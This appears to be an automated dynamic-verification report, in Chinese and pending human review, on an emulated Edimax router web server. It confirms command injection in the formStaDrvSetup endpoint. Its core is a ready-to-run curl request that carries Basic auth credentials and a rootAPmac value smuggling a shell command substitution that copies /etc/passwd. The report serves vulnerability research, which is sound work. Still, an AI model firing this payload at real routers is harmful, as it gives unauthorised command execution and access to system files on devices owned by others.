# 动态验证（待人工复核）

- 目标：`/home/vboxuser/cross-fw/edimax/rootfs/bin/webs`
- 架构 / 运行时：mipsel / chroot+qemu-mipsel
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 0 · `formStaDrvSetup` → system[ci]

- 结论：**动态确认（命令执行）**
- 源：websGetVar(rootAPmac) · via `cmd` · 端点 `/goform/formStaDrvSetup`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `rootAPmac` = `00:11:22:33:44…（59B）` | 命令已执行 | 退出码 0x00000000 |

```
curl -sS -X POST "http://127.0.0.1:80/goform/formStaDrvSetup" -H "Host: 127.0.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" -H "Authorization: Basic YWRtaW46MTIzNA==" --data "rootAPmac=00%3A11%3A22%3A33%3A44%3A55%27%24%28cp%20/etc/passwd%20/tmp/fwmap_mango_proof%29%27"
```

